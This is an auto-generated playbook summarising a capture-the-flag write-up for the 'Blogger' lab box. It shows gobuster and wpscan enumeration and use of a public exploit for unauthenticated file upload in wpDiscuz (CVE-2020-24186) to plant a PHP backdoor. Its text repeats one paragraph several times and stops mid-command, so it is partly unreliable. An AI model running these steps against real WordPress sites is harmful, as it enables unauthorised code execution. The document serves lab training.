# Reconnaissance

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E491D21DDDFCD337`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/ProvingGrounds/Blogger/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/ProvingGrounds/Blogger/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** CTFs
**Difficulty:** 

## Description

gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 100 One particularly interesting directory is /assets/fonts/, as it has a blog directory with a whole new website (which is quite unusual) Here, we can see a wordpress blog with a login form. Some of the pages also leak the hostname as blogger.thm

## Concept

gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 100 One particularly interesting directory is /assets/fonts/, as it has a blog directory with a whole new website (which is quite unusual) Here, we can see a wordpress blog with a login form. Some of the pages also leak the hostname as blogger.thm

## Objective

Reproduce the documented solution for Reconnaissance and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- gobuster
- wpscan

## Tools

nmap, gobuster, netcat, python, file

## Phases

### analysis: gobuster

gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 100 One particularly interesting directory is /assets/fonts/, as it has a blog directory with a whole new website (which is quite unusual) Here, we can see a wordpress blog with a login form. Some of the pages also leak the hostname as blogger.thm

**Expected:** ===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://{target_ip}/
[+] Method:                  GET
[+] Threads:                 100
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.3
[+] Timeout:                 10s
===============================================================
2023/05/08 22:48:01 Starting gobuster in directory enumeration mode
===============================================================
/assets               (Status: 301) [Size: 319] [--> http://{target_ip}/assets/]
/css                  (Status: 301) [Size: 316] [--> http://{target_ip}/css/]
/js                   (Status: 301) [Size: 315] [--> http://{target_ip}/js/]
/images               (Status: 301)

### recon: wpscan

We can enumerate wordpress: wpscan --url http://blogger.thm/assets/fonts/blog --plugins-detection mixed -e One thing this finds is that there is unauthenticated file upload through the comments (and thus RCE since we can view and execute php files in the uploads) We can run searchsploit wpDiscuz and then searchsploit -m php/webapps/49967.py to get a script to use for unauthenticated RCE Per the exploit, I do the following to get a php backdoor on the page: python3 49967.py -u http://blogger.thm/

**Expected:** [!] Title: Comments - wpDiscuz 7.0.0 - 7.0.4 - Unauthenticated Arbitrary File Upload
    Fixed in: 7.0.5
    References:
     - https://wpscan.com/vulnerability/92ae2765-dac8-49dc-a361-99c799573e61
     - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2020-24186
     - https://www.wordfence.com/blog/2020/07/critical-arbitrary-file-upload-vulnerability-patched-in-wpdiscuz-plugin/
     - https://plugins.trac.wordpress.org/changeset/2345429/wpdiscuz

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/ProvingGrounds/Blogger/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/ProvingGrounds/Blogger/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
